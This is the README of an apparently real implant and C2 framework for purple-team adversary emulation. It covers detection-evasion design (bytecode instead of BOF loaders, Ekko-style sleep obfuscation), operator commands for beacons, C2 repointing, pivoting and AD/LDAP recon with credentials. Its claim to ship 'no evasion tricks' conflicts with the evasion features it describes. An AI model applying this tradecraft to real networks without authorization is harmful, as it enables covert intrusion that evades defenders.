<p align="center">
  <img src="docs/logo.png" alt="CUBER logo" width="512">
</p>

# CUBER : a threat emulation bytecode vm

CUBER is a bytecode implant framework for adversary emulation and
purple-team work. One small binary on the target runs a VM; everything
the operator sends afterwards (recon, tooling, cleanup) is bytecode
executed by that VM, never native code staged in memory.

Everything on this page is a real run: console and agent over the wire,
actual binaries, real timings. Only the demo machine's hostname is a
prop. Nothing else is scripted.

This Wonderful project has been introducted in [this blog post](https://nobisd.fr/en/posts/virtualized-edr-evasion/).

## Why bytecode instead of a BOF

A compiled-C BOF needs a loader gesture on target: allocate memory,
write the object, flip pages to RX/RWX, jump through a function
pointer. Defenders are good at catching exactly that. In CUBER the
payload is data, and the only thing that ever executes is the
interpreter that was already on disk.

| | compiled-C BOF | CUBER |
|---|---|---|
| staging | allocate, write, flip to RX/RWX, jump | bytecode lands in RW heap and stays there |
| execution | call into unbacked memory through a pointer | the interpreter walks the bytecode; nothing is jumped to |
| native calls | resolved and patched by an in-memory loader | resolved by name via the OS loader, called through a guarded wrapper |
| new behavior | new artifact, same load pattern, every time | one more job over the wire; the binary never changes |
| audit | re-run approximate source | replay the exact bytes from both camps' captures |

The last row is the point of the tool for purple work: the bytecode is
the evidence, byte for byte on both sides. You vary the payload, not
the pattern.

## Quick start

```sh
cmake -S . -B build -DCMAKE_BUILD_TYPE=Release
cmake --build build -j
./build/cuber examples/arith.bc      # the VM runs plain bytecode
```

The engagement loop: one terminal runs the (headless) server, one runs the
operator client, the target runs one binary with the agent.

```sh
python3 server/cube_server.py --port 9001     # prints its control port
python3 server/cube_client.py -p <ctl-port>   # the console, from anywhere
./cuber -n agents/cube_agent.bc               # on the target
```

```sh
cube> use 1
cube(1·linux)> runbc sysinfo
cube(1·linux)> runbc proc_list
cube(1·linux)> download /etc/hostname hostname.txt
cube(1·linux)> c2 jitter 400          # beacon now sleeps 0–800ms extra
```

The server can run headless (`--headless --ctl 9000`) and be driven
from anywhere with `python3 server/cube_client.py --port 9000`; same
commands, local files pushed for you.

## Demonstrations

### Build once, run anywhere

![](demos/demo-deploy.gif)

One C11 codebase: ~65 KB on Linux, ~81 KB cross-compiled with MinGW for
Windows (demo under Wine). The agent itself is under 10 KB of bytecode.
Capabilities are bytecode modules, never compiled in.

### The operator console

![](demos/demo-console.gif)

Agents register, you pick one, every interaction is a job with streamed
output. `modules` shows what the beacon actually has loaded. Directory
listing, file reads and the recon builtins fork nothing. The server is
always headless: you drive it with the operator client
(`python3 server/cube_client.py --port <ctl-port>`), same commands, local
files pushed for you.

### Dynamic FFI from a job

![](demos/demo-ffi.gif)

This whole job was sent to a live agent with `runbc`. It resolves
`uname` and `sysconf` by name at runtime and decodes a real
`struct utsname` out of a pinned buffer:

```python
def main():
    f_uname = ffi.import_("libc.so.6", "uname")
    f_sysconf = ffi.import_("libc.so.6", "sysconf")

    buf = mem.new(390)                 # struct utsname on the VM heap
    rc = ffi.call(f_uname, mem.ptr(buf))
    if rc != 0:
        print("ffi: uname rc =", rc)
        return 1

    b = mem.read(buf, 0, 390)          # char[65] fields at fixed offsets
    print("sysname  :", enc.cstrz_to_str(bytes.slice(b, 0, 65)))
    print("nodename :", enc.cstrz_to_str(bytes.slice(b, 65, 65)))
    print("release  :", enc.cstrz_to_str(bytes.slice(b, 130, 65)))
    print("version  :", enc.cstrz_to_str(bytes.slice(b, 195, 65)))
    print("machine  :", enc.cstrz_to_str(bytes.slice(b, 260, 65)))

    print("cpus     :", ffi.call(f_sysconf, 84))  # _SC_NPROCESSORS_ONLN
    return 0
```

Any C library on the box becomes an API the agent can call at runtime.
`vm ffi` lists resolved symbols, and every call runs under the fault
guard: a wrong signature is an error value, not a dead beacon.

### Same bytecode on Linux and Windows

![](demos/demo-crossplat.gif)

One bytecode file, two runtimes, same result. The cross-build is
warning-clean and part of the regression suite.

### Repoint the beacon at runtime

![](demos/demo-c2ops.gif)

Transports and C2 endpoints are runtime config. Each agent carries
several ways to reach you: persistent TCP, HTTP beacons, HTTPS (POST
through the VM's HTTP layer: libcurl, or native WinHTTP on Windows
builds), and link mode, where an agent relays
downstream agents through its own socket. `c2 set transport|host|port`
takes effect on the next beacon cycle, mid-engagement, no re-drop.

### Hook the beacon's Sleep, from a job

![](demos/demo-hooks.gif)

A job installs a dispatch hook on the agent's sleep API and stays
resident: each sleep XOR-encrypts the payload for the whole wait and
restores it on wake. This is the Ekko-style sleep-obfuscation pattern,
done entirely from bytecode: nothing patched on disk, nothing loaded
twice. `vm hooks` lists what is live.

### A crashing job never kills the beacon

![](demos/demo-robust.gif)

A job that divides by zero reports its failure and is gone. Stack,
frames, memory and sockets are exactly what they were before.
`vm stat` / `vm mem` introspect a beacon that has been up for days.

### Recon without child processes

![](demos/demo-recon.gif)

DNS and LDAP through raw FFI sockets: no `nslookup`, no `ldapsearch`,
no forked process next to the implant. Windows builtins cover
`DsGetDcName`, NetApi32 users/groups/sessions/shares and the Toolhelp
snapshot walk, same discipline.

AD-shaped helpers are built into the console:

```sh
cube(1·linux)> dns _ldap._tcp.dc._msdcs.corp.local srv   # find the DCs
cube(2·win)>   ad dc                                      # DC + forest + sites
cube(2·win)>   ad sessions                                # who is connected now
cube(2·win)>   ldap ou=people,dc=corp,dc=local "(objectClass=person)" \
                         bind=corp\jdupont pass=...
```

### Chain agents behind a single exit

![](demos/demo-chain.gif)

An agent in link mode accepts TCP from downstream agents and muxes them
through its own socket: two agents, one network exit, remote jobs
answered through the relay. Segment pivoting without new beachheads.

## Modules are written in python-like subset

Jobs are CUBE (`.cube`), a Python-readable subset compiled to bytecode.

Exemple : 

```python
lib("kernel32.dll")
extern("BOOL WINAPI GetComputerNameW(LPWSTR lpBuffer, LPDWORD nSize)")

def main():
    max_w = 256
    namebuf = mem.new(max_w * 2)
    nsize = mem.new(4)
    mem.set_le(nsize, 0, 4, max_w)
    if GetComputerNameW(mem.ptr(namebuf), mem.ptr(nsize)) == 0:
        print("GetComputerNameW failed, gle=", ffi.last_err())
        return 0
    name = enc.utf16lez_to_str(mem.read(namebuf, 0, max_w * 2), 0, mem.get_le(nsize, 0, 4))
    print("name=", name)
    return 0

```

The FFI layer is the interesting part: resolve a symbol by name, call
it, pass `mem.ptr(...)` buffers for structs, the same workflow you
would use in C, scripted. Every native call runs under the fault guard;
get the signature wrong and you get an error value, not a dead implant.
`wrappers/` ships ready-made modules for both platforms, runnable from
the console by bare name.

## Layout

| piece | what it is |
|---|---|
| `src/` | C11 VM (stack, procs, typed config), hostcalls, platform layer |
| `tools/` | `cube_lang` compiler, `bcasm` assembler, debugger, test harnesses |
| `wrappers/` | the purple-team module pack |
| `agents/` | the bytecode agent + server-side builtins |
| `server/` | operator console server (listeners, sqlite state, remote baking), operator client |
| `demos/` | demo capture and render scripts, demo payloads |
| `docs/` | full documentation, in English |

## Testing

The repo runs a full regression on every change: VM unit tests, bytecode
suites, native-FFI suites (including deliberate faults), wrapper smoke,
a real server+agent end-to-end (TCP and HTTP, including an agent that
re-points its C2 live), the cross-build, plus a YARA-corpus audit of the
output binaries.

```sh
bash tools/test_nonregression.sh
python3 tools/test_cube_e2e.py
```

Defenders: read the source. Detection engineering against tooling you
fully understand is the point of purple work.

## Scope

CUBER ships no exploits, no evasion tricks, no credential theft. It is
a programmable runtime for authorized engagements; what you run on it
is yours, and so is the authorization. Use it on networks you are paid
to be on.
